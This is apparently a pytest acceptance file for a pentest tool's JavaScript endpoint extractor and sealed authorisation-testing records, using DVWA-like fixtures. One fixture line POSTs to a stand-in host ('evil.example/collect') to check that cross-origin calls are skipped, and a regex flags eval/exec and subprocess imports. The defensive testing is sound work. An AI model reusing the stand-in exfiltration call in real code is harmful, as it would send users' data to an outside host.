"""GCD-AB acceptance — fase GCD-A (contracts) + GCD-B (``jsx-v1`` JS endpoint extractor).

See ``docs/BAC_AUTHBYPASS_GCD_PROPOSAL.md``. Proves (pure, no network I/O):

GCD-A
  * crawl / candidate seals WITHOUT the new GCD fields are byte-identical to the pre-GCD
    path (same schema + domain) — explicit version bump only when GCD fields are present;
  * crawl v2 (``script_endpoints``), FUNCTION_GRAPH v1 and candidate v3 (``gcd`` block)
    seal deterministically, verify, and are tamper-evident;
  * enums / shapes are enforced (unknown method, GET with body, unsorted children, PARENT
    with a child_kind, non-deterministic graph id, query in a template → rejected).

GCD-B
  * a fixture mirroring the DVWA Authorisation Bypass page (XHR GET + fetch POST JSON)
    yields exactly the two API endpoints, with method, content type and body KEY names;
  * fetch / XHR / jQuery / axios shapes are recognised; runtime-built URLs, cross-origin
    and non-HTTP URLs are skipped AND counted; comments, strings and regex literals do not
    produce phantom calls; output is deterministic and contract-valid;
  * the extractor never executes target JS (no eval/exec / JS engine in the module).

Run: python tests/test_stage7_bac_gcd_contract_jsx.py  (or via pytest)
"""
import copy
import os
import re
import sys

_HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, os.path.dirname(_HERE))

import pytest

from pentest_subsystem import authz_js_extract as jx
from pentest_subsystem import authz_matrix_contract as amc
from pentest_subsystem.boundary_contract import _with_integrity

STAGE_7_BAC_GCD_AB_CONTRACT_JSX_ACCEPTANCE = "apts-stage7-bac-gcd-ab-a-b-acceptance-v1"

ORIGIN = "http://127.0.0.1:80/dvwa"
PAGE = "http://127.0.0.1:80/dvwa/vulnerabilities/authbypass/"
SCRIPT = "http://127.0.0.1:80/dvwa/vulnerabilities/authbypass/authbypass.js"
P_TMPL = "/dvwa/vulnerabilities/authbypass/"
S_TMPL = "/dvwa/vulnerabilities/authbypass/authbypass.js"

# Shape-equivalent of the DVWA authbypass client (written for this test, not a copy).
AUTHBYPASS_LIKE_JS = r"""
// fetch('/should/not/appear.php') -- inside a comment
/* xhr.open('DELETE', 'nope.php') */
function save(id) {
    var fn = document.getElementById('fn_' + id).value;
    fetch('change_user_details.php', {
        method: 'POST',
        headers: { 'Accept': 'application/json', 'Content-Type': 'application/json' },
        body: JSON.stringify({ 'id': id, 'first_name': fn, surname: sn })
    }).then((r) => r.json());
}
function load() {
    var xhr = new XMLHttpRequest();
    xhr.open('GET', 'get_user_data.php', true);
    xhr.onreadystatechange = function () { if (this.readyState !== 4) { return; } };
    xhr.send();
}
var re = /fetch\('x'\)|"quoted"/g;
var s = "xhr.open('PUT', 'string-only.php')";
"""

MULTI_SHAPE_JS = r"""
$.ajax({ url: '/dvwa/api/item.php', type: 'post', data: { name: n, qty: q } });
$.get('/dvwa/api/list.php');
$.post('/dvwa/api/note.php', { body: b });
axios.patch('/dvwa/api/profile/42', { email: e, nick: k });
axios({ url: '/dvwa/api/admin.php', method: 'delete' });
fetch(`/dvwa/api/${id}/dyn.php`);
fetch('/dvwa/api/' + id);
fetch('https://evil.example/collect', { method: 'POST' });
fetch('javascript:void(0)');
fetch(u, { method: 'POST' });
var r = new XMLHttpRequest();
r.open(verb, '/dvwa/api/verb.php');
var q = new XMLHttpRequest();
q.open('POST', '/dvwa/api/form.php');
q.setRequestHeader('Content-Type', 'application/x-www-form-urlencoded; charset=UTF-8');
q.send('a=1&b=2');
fetch('/dvwa/api/search.php', { method: 'POST', body: new URLSearchParams({ term: t }) });
window.fetch('/dvwa/api/win.php');
obj.fetch('/dvwa/api/not-global.php');
"""


def _ext(js, page=PAGE, script=SCRIPT, origin=ORIGIN):
    return jx.extract(js, script_url=script, page_url=page, origin=origin)


def _by(endpoints):
    return {(e["method"], e["url_template"]): e for e in endpoints}


# -- GCD-B -------------------------------------------------------------------
def test_authbypass_like_page_yields_exactly_two_api_endpoints():
    r = _ext(AUTHBYPASS_LIKE_JS)
    assert r["extractor_version"] == "jsx-v1"
    eps = _by(r["endpoints"])
    assert set(eps) == {
        ("GET", "/dvwa/vulnerabilities/authbypass/get_user_data.php"),
        ("POST", "/dvwa/vulnerabilities/authbypass/change_user_details.php"),
    }
    post = eps[("POST", "/dvwa/vulnerabilities/authbypass/change_user_details.php")]
    assert post["content_type"] == "application/json"
    assert post["body_keys"] == ["first_name", "id", "surname"]
    get = eps[("GET", "/dvwa/vulnerabilities/authbypass/get_user_data.php")]
    assert get["content_type"] is None and get["body_keys"] == []
    for e in r["endpoints"]:
        assert e["parent_template"] == P_TMPL and e["script_template"] == S_TMPL
        amc.check_script_endpoint(e)
    assert r["stats"]["calls_seen"] == 2 and r["stats"]["extracted"] == 2


def test_multi_shapes_recognised_and_skips_counted():
    r = _ext(MULTI_SHAPE_JS)
    eps = _by(r["endpoints"])
    assert eps[("POST", "/dvwa/api/item.php")]["body_keys"] == ["name", "qty"]
    assert eps[("POST", "/dvwa/api/item.php")]["content_type"] == \
        "application/x-www-form-urlencoded"
    assert ("GET", "/dvwa/api/list.php") in eps
    assert eps[("POST", "/dvwa/api/note.php")]["body_keys"] == ["body"]
    patch = eps[("PATCH", "/dvwa/api/profile/{id}")]  # templatized like the crawler
    assert patch["content_type"] == "application/json" and patch["body_keys"] == ["email", "nick"]
    assert ("DELETE", "/dvwa/api/admin.php") in eps
    form = eps[("POST", "/dvwa/api/form.php")]
    assert form["content_type"] == "application/x-www-form-urlencoded"
    assert form["body_keys"] == ["a", "b"]
    assert eps[("POST", "/dvwa/api/search.php")]["body_keys"] == ["term"]
    assert ("GET", "/dvwa/api/win.php") in eps
    assert ("GET", "/dvwa/api/not-global.php") not in eps
    st = r["stats"]
    assert st["dynamic_url"] == 3          # template literal, concatenation, variable
    assert st["dynamic_method"] == 1       # r.open(verb, ..)
    assert st["cross_origin"] == 1
    assert st["non_http"] == 1
    assert not any("evil" in e["url_template"] for e in r["endpoints"])


def test_relative_urls_resolve_against_page_not_script():
    r = _ext("fetch('api.php');", page="http://127.0.0.1:80/dvwa/a/b/",
             script="http://127.0.0.1:80/dvwa/static/js/app.js")
    assert [e["url_template"] for e in r["endpoints"]] == ["/dvwa/a/b/api.php"]


def test_deterministic_and_sorted():
    a, b = _ext(MULTI_SHAPE_JS), _ext(MULTI_SHAPE_JS)
    assert a == b
    keys = [(e["method"], e["url_template"]) for e in a["endpoints"]]
    assert keys == sorted(keys)


def test_duplicate_calls_merge_body_keys():
    js = ("fetch('x.php',{method:'POST',body:JSON.stringify({a:1})});"
          "fetch('x.php',{method:'POST',body:JSON.stringify({b:2})});")
    (ep,) = _ext(js)["endpoints"]
    assert ep["body_keys"] == ["a", "b"] and ep["content_type"] == "application/json"


def test_garbage_and_oversize_input_never_raise():
    for junk in (None, 123, "", "fetch(", "xhr.open('GET'", "'unterminated", "/[/"):
        r = _ext(junk)
        assert r["endpoints"] == [] or isinstance(r["endpoints"], list)
    big = "fetch('a.php');" + " " * (jx.MAX_JS_BYTES + 10) + "fetch('b.php');"
    r = _ext(big)
    assert r["stats"]["truncated"] is True
    assert [e["url_template"] for e in r["endpoints"]] == ["/dvwa/vulnerabilities/authbypass/a.php"]


def test_script_srcs_same_origin_only():
    html = ('<script src="authbypass.js"></script><script src=\'/dvwa/js/x.js\'></script>'
            '<script src="https://cdn.example/lib.js"></script><script>inline()</script>')
    assert jx.script_srcs(html, page_url=PAGE, origin=ORIGIN) == [
        "http://127.0.0.1:80/dvwa/js/x.js",
        "http://127.0.0.1:80/dvwa/vulnerabilities/authbypass/authbypass.js",
    ]


def test_extractor_never_executes_js():
    src = open(jx.__file__, encoding="utf-8").read()
    code = re.sub(r'""".*?"""', "", src, flags=re.S)
    assert not re.search(r"(?<![.\w])(eval|exec|compile)\s*\(", code)  # re.compile is fine
    assert not re.search(r"import\s+(js2py|execjs|quickjs|dukpy|subprocess)", code)


# -- GCD-A: crawl v2 ---------------------------------------------------------
def _crawl_core(with_eps):
    core = {"crawl_id": amc.crawl_id(ORIGIN, "id-admin"), "target_origin": ORIGIN,
            "identity_id": "id-admin", "entries": []}
    if with_eps:
        core["script_endpoints"] = _ext(AUTHBYPASS_LIKE_JS)["endpoints"]
    return core


def test_crawl_v1_seal_byte_identical_without_gcd_fields():
    core = _crawl_core(False)
    rec = amc.seal_crawl(core)
    assert rec["schema_version"] == amc.CRAWL_SCHEMA
    assert rec == _with_integrity({"schema_version": amc.CRAWL_SCHEMA, **core},
                                  domain=amc.CRAWL_DOMAIN)
    assert amc.verify_crawl(rec)


def test_crawl_v2_with_script_endpoints_seals_and_is_tamper_evident():
    rec = amc.seal_crawl(_crawl_core(True))
    assert rec["schema_version"] == amc.CRAWL_SCHEMA_V2
    assert amc.verify_crawl(rec)
    assert rec == amc.seal_crawl(_crawl_core(True))
    bad = copy.deepcopy(rec)
    bad["script_endpoints"][0]["body_keys"] = ["injected"]
    assert not amc.verify_crawl(bad)
    downgraded = copy.deepcopy(rec)
    downgraded["schema_version"] = amc.CRAWL_SCHEMA
    assert not amc.verify_crawl(downgraded)


def test_crawl_v2_rejects_bad_script_endpoints():
    core = _crawl_core(True)
    core["script_endpoints"] = list(reversed(core["script_endpoints"]))
    with pytest.raises(amc.AuthzMatrixError):
        amc.seal_crawl(core)
    ep = dict(_ext(AUTHBYPASS_LIKE_JS)["endpoints"][0])
    for mutate in (
        {"method": "TRACE"},
        {"body_keys": ["x"]},                       # GET with body
        {"url_template": "/a.php?id=1"},            # query in template
        {"url_template": "http://h/a.php"},
        {"extractor_version": "jsx-v0"},
        {"content_type": "text/plain"},
    ):
        with pytest.raises(amc.AuthzMatrixError):
            amc.check_script_endpoint({**ep, **mutate})
    with pytest.raises(amc.AuthzMatrixError):
        amc.check_script_endpoint({**ep, "raw_body": "{}"})


# -- GCD-A: function graph ---------------------------------------------------
def _graph_core(axis={"name": "security_level", "value": "medium"}):
    children = sorted(
        ({"kind": amc.CHILD_KIND_SCRIPT, "method": e["method"], "url_template": e["url_template"],
          "content_type": e["content_type"], "body_keys": e["body_keys"],
          "source_script_template": e["script_template"]}
         for e in _ext(AUTHBYPASS_LIKE_JS)["endpoints"]),
        key=lambda c: amc.child_key(c["method"], c["url_template"]))
    return {"graph_id": amc.function_graph_id(ORIGIN, "id-admin", "GET", P_TMPL, axis),
            "target_origin": ORIGIN, "owner_identity_id": "id-admin",
            "parent": {"method": "GET", "url_template": P_TMPL}, "axis": axis,
            "children": children, "extractor_version": "jsx-v1"}


def test_function_graph_seals_deterministically():
    rec = amc.seal_function_graph(_graph_core())
    assert rec["schema_version"] == amc.FUNCTION_GRAPH_SCHEMA
    assert amc.verify_function_graph(rec)
    assert rec == amc.seal_function_graph(_graph_core())
    # the axis is part of the identity: another level → another graph id
    other = _graph_core({"name": "security_level", "value": "high"})
    assert other["graph_id"] != _graph_core()["graph_id"]
    assert amc.function_graph_id(ORIGIN, "id-admin", "GET", P_TMPL, None).startswith("fgraph-")
    bad = copy.deepcopy(rec)
    bad["children"][0]["method"] = "POST"
    assert not amc.verify_function_graph(bad)


def test_function_graph_rejects_bad_shapes():
    for patch in (
        lambda c: c.update(graph_id="fgraph-0000000000000000"),
        lambda c: c.update(children=list(reversed(c["children"]))),
        lambda c: c.update(axis={"name": "Security Level", "value": "low"}),
        lambda c: c.update(extractor_version="jsx-v9"),
        lambda c: c["children"][0].update(kind="IFRAME"),
        lambda c: c["children"][0].update(kind=amc.CHILD_KIND_LINK),  # LINK w/ script src
        lambda c: c["children"].append(dict(c["children"][0])),       # duplicate
        lambda c: c["children"].insert(0, {"kind": amc.CHILD_KIND_LINK, "method": "GET",
                                           "url_template": P_TMPL, "content_type": None,
                                           "body_keys": [], "source_script_template": None}),
    ):
        core = _graph_core()
        patch(core)
        with pytest.raises(amc.AuthzMatrixError):
            amc.seal_function_graph(core)


# -- GCD-A: candidate v3 -----------------------------------------------------
def _cand_core(**extra):
    core = {"candidate_id": "cand-x", "pair": {"u1": "a", "u2": "b", "relation": "BFLA"},
            "candidate": {"method": "GET", "endpoint_template": P_TMPL, "mutation": "M1"},
            "validators": [{"id": "V1", "ok": True}], "verdict": "REFUTED",
            "rollback_status": "NOT_NEEDED"}
    core.update(extra)
    return core


def _gcd(**over):
    g = {"graph_id": _graph_core()["graph_id"], "node_role": amc.NODE_ROLE_CHILD,
         "child_kind": amc.CHILD_KIND_SCRIPT, "parent_template": P_TMPL,
         "axis": {"name": "security_level", "value": "medium"},
         "guard_profile": {"parent": amc.GUARD_DENY, "children": {
             amc.child_key("GET", P_TMPL + "get_user_data.php"): amc.GUARD_ALLOW,
             amc.child_key("POST", P_TMPL + "change_user_details.php"): amc.GUARD_ALLOW}}}
    g.update(over)
    return g


def test_candidate_v1_v2_unchanged_v3_with_gcd():
    v1 = amc.seal_candidate(_cand_core())
    assert v1 == _with_integrity({"schema_version": amc.CANDIDATE_SCHEMA, **_cand_core()},
                                 domain=amc.CANDIDATE_DOMAIN)
    v2 = amc.seal_candidate(_cand_core(candidate_source="CRAWL"))
    assert v2["schema_version"] == amc.CANDIDATE_SCHEMA_V2
    v3 = amc.seal_candidate(_cand_core(candidate_source="CRAWL", gcd=_gcd()))
    assert v3["schema_version"] == amc.CANDIDATE_SCHEMA_V3
    assert amc.verify_candidate(v1) and amc.verify_candidate(v2) and amc.verify_candidate(v3)
    v3_no_src = amc.seal_candidate(_cand_core(gcd=_gcd()))
    assert v3_no_src["schema_version"] == amc.CANDIDATE_SCHEMA_V3
    tampered = copy.deepcopy(v3)
    tampered["gcd"]["guard_profile"]["parent"] = amc.GUARD_ALLOW
    assert not amc.verify_candidate(tampered)


def test_candidate_v3_rejects_bad_gcd_block():
    for over in (
        {"node_role": "SIBLING"},
        {"node_role": amc.NODE_ROLE_PARENT},                    # PARENT w/ child_kind
        {"child_kind": None},                                   # CHILD w/o kind
        {"graph_id": "graph-1"},
        {"parent_template": "dvwa/x"},
        {"guard_profile": {"parent": "MAYBE", "children": {}}},
        {"guard_profile": {"parent": "DENY", "children": {"nospace": "ALLOW"}}},
    ):
        with pytest.raises(amc.AuthzMatrixError):
            amc.seal_candidate(_cand_core(gcd=_gcd(**over)))
    ok_parent = _gcd(node_role=amc.NODE_ROLE_PARENT, child_kind=None, guard_profile=None)
    assert amc.verify_candidate(amc.seal_candidate(_cand_core(gcd=ok_parent)))
    bad = _gcd()
    bad["extra"] = 1
    with pytest.raises(amc.AuthzMatrixError):
        amc.seal_candidate(_cand_core(gcd=bad))


if __name__ == "__main__":
    sys.exit(pytest.main([__file__, "-q"]))
